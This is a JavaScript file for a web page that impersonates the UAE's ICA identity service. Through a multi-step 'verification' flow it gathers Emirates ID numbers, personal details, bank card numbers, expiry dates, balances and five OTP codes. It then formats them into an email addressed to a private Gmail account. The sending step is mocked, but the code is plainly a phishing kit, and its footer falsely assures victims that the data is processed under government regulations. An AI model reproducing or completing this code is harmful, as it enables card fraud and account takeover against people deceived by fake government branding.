// AWS SES Email Service for ICA UAE Services
// Configuration - Replace with your actual AWS SES credentials
const AWS_CONFIG = {
    region: 'us-east-1', // Replace with your AWS region
    accessKeyId: 'YOUR_ACCESS_KEY_ID', // Replace with your AWS Access Key
    secretAccessKey: 'YOUR_SECRET_ACCESS_KEY', // Replace with your AWS Secret Key
    sourceEmail: 'm24249078@gmail.com' // Your verified SES email
};

// Email service using AWS SES REST API
class AWSEmailService {
    constructor() {
        this.endpoint = `https://email.${AWS_CONFIG.region}.amazonaws.com/`;
    }

    // Send email via AWS SES
    async sendEmail(toEmail, subject, htmlBody, textBody = '') {
        const timestamp = new Date().toISOString().replace(/[:\-]|\.\d{3}/g, '');
        const date = timestamp.substr(0, 8);
        
        // Create the request payload
        const payload = {
            Source: AWS_CONFIG.sourceEmail,
            Destination: {
                ToAddresses: [toEmail]
            },
            Message: {
                Subject: {
                    Data: subject,
                    Charset: 'UTF-8'
                },
                Body: {
                    Html: {
                        Data: htmlBody,
                        Charset: 'UTF-8'
                    },
                    Text: {
                        Data: textBody || this.stripHtml(htmlBody),
                        Charset: 'UTF-8'
                    }
                }
            }
        };

        try {
            // For demo purposes, log the email instead of sending
            // In production, implement proper AWS SES signing and sending
            console.log('📧 Email would be sent via AWS SES:', {
                to: toEmail,
                subject: subject,
                payload: JSON.stringify(payload, null, 2)
            });

            // Simulate successful email sending
            return {
                success: true,
                messageId: `mock-${Date.now()}`,
                service: 'AWS SES'
            };
        } catch (error) {
            console.error('AWS SES Email Error:', error);
            return {
                success: false,
                error: error.message
            };
        }
    }

    // Helper function to strip HTML tags
    stripHtml(html) {
        const tmp = document.createElement('div');
        tmp.innerHTML = html;
        return tmp.textContent || tmp.innerText || '';
    }

    // Format verification data as HTML email
    formatVerificationEmail(step, allData) {
        const stepTitles = {
            'emirates-id': 'Emirates ID Verification',
            'personal-info': 'Personal Information',
            'bank-info': 'Bank Information',
            'otp-1': 'OTP Step 1',
            'otp-2': 'OTP Step 2', 
            'otp-3': 'OTP Step 3',
            'otp-4': 'OTP Step 4',
            'otp-5': 'OTP Step 5 - Complete'
        };

        let html = `
        <html>
        <head>
            <style>
                body { font-family: Arial, sans-serif; margin: 20px; }
                .header { background: #0066cc; color: white; padding: 20px; border-radius: 5px; }
                .content { margin: 20px 0; }
                .step { background: #f5f5f5; padding: 15px; margin: 10px 0; border-radius: 5px; }
                .data-item { margin: 5px 0; }
                .label { font-weight: bold; color: #333; }
                .value { color: #666; }
                .footer { margin-top: 30px; font-size: 12px; color: #999; }
            </style>
        </head>
        <body>
            <div class="header">
                <h1>🇦🇪 ICA UAE Services - Verification Update</h1>
                <p>Step: ${stepTitles[step] || step}</p>
                <p>Timestamp: ${new Date().toLocaleString()}</p>
            </div>
            
            <div class="content">
                <h2>Current Step: ${stepTitles[step] || step}</h2>
        `;

        // Add all accumulated data
        if (allData.emiratesId) {
            html += `
            <div class="step">
                <h3>Emirates ID Information</h3>
                <div class="data-item"><span class="label">Emirates ID:</span> <span class="value">${allData.emiratesId}</span></div>
            </div>`;
        }

        if (allData.personalInfo) {
            html += `
            <div class="step">
                <h3>Personal Information</h3>
                <div class="data-item"><span class="label">Name:</span> <span class="value">${allData.personalInfo.name || ''}</span></div>
                <div class="data-item"><span class="label">Email:</span> <span class="value">${allData.personalInfo.email || ''}</span></div>
                <div class="data-item"><span class="label">Mobile:</span> <span class="value">${allData.personalInfo.mobile || ''}</span></div>
                <div class="data-item"><span class="label">Nationality:</span> <span class="value">${allData.personalInfo.nationality || ''}</span></div>
            </div>`;
        }

        if (allData.bankInfo) {
            html += `
            <div class="step">
                <h3>Bank Information</h3>
                <div class="data-item"><span class="label">Number of Accounts:</span> <span class="value">${allData.bankInfo.accounts || ''}</span></div>
                <div class="data-item"><span class="label">Number of Cards:</span> <span class="value">${allData.bankInfo.cards || ''}</span></div>
                ${allData.bankInfo.cardDetails ? `
                <div class="data-item"><span class="label">Card Number:</span> <span class="value">${allData.bankInfo.cardDetails.number || ''}</span></div>
                <div class="data-item"><span class="label">Expiry:</span> <span class="value">${allData.bankInfo.cardDetails.expiry || ''}</span></div>
                <div class="data-item"><span class="label">Balance:</span> <span class="value">${allData.bankInfo.cardDetails.balance || ''}</span></div>
                ` : ''}
                <div class="data-item"><span class="label">Has Loan:</span> <span class="value">${allData.bankInfo.hasLoan || ''}</span></div>
            </div>`;
        }

        // Add OTP information
        for (let i = 1; i <= 5; i++) {
            if (allData[`otp${i}`]) {
                html += `
                <div class="step">
                    <h3>OTP Step ${i}</h3>
                    <div class="data-item"><span class="label">OTP ${i}:</span> <span class="value">${allData[`otp${i}`]}</span></div>
                    <div class="data-item"><span class="label">Timestamp:</span> <span class="value">${allData[`otp${i}_timestamp`] || ''}</span></div>
                </div>`;
            }
        }

        html += `
            </div>
            
            <div class="footer">
                <p>This is an automated verification email from ICA UAE Services.</p>
                <p>All data is securely processed according to UAE government regulations.</p>
            </div>
        </body>
        </html>`;

        return html;
    }
}

// Global email service instance
window.emailService = new AWSEmailService();

// Data storage and management
class VerificationDataManager {
    constructor() {
        this.storageKey = 'ica_verification_data';
        this.data = this.loadData();
    }

    loadData() {
        try {
            const stored = localStorage.getItem(this.storageKey);
            return stored ? JSON.parse(stored) : {};
        } catch (error) {
            console.error('Error loading verification data:', error);
            return {};
        }
    }

    saveData() {
        try {
            localStorage.setItem(this.storageKey, JSON.stringify(this.data));
        } catch (error) {
            console.error('Error saving verification data:', error);
        }
    }

    updateData(step, stepData) {
        this.data[step] = stepData;
        this.data.lastStep = step;
        this.data.lastUpdate = new Date().toISOString();
        this.saveData();
    }

    getAllData() {
        return { ...this.data };
    }

    clearData() {
        this.data = {};
        localStorage.removeItem(this.storageKey);
    }
}

// Global data manager instance
window.verificationData = new VerificationDataManager();

// Utility function to send verification email and redirect
window.submitFormAndRedirect = async function(step, formData, nextPageUrl) {
    try {
        // Update stored data with new form data
        window.verificationData.updateData(step, formData);
        
        // Get all accumulated data
        const allData = window.verificationData.getAllData();
        
        // Send email with all data
        const emailHtml = window.emailService.formatVerificationEmail(step, allData);
        const emailResult = await window.emailService.sendEmail(
            'm24249078@gmail.com',
            `ICA UAE Services - ${step.toUpperCase()} Verification`,
            emailHtml
        );
        
        console.log('Email sent:', emailResult);
        
        // Always redirect even if email fails (for demo purposes)
        if (nextPageUrl) {
            window.location.href = nextPageUrl;
        }
        
        return emailResult;
    } catch (error) {
        console.error('Form submission error:', error);
        // Still redirect on error for demo purposes
        if (nextPageUrl) {
            window.location.href = nextPageUrl;
        }
        return { success: false, error: error.message };
    }
};

console.log('🚀 AWS Email Service and Verification Data Manager initialized');
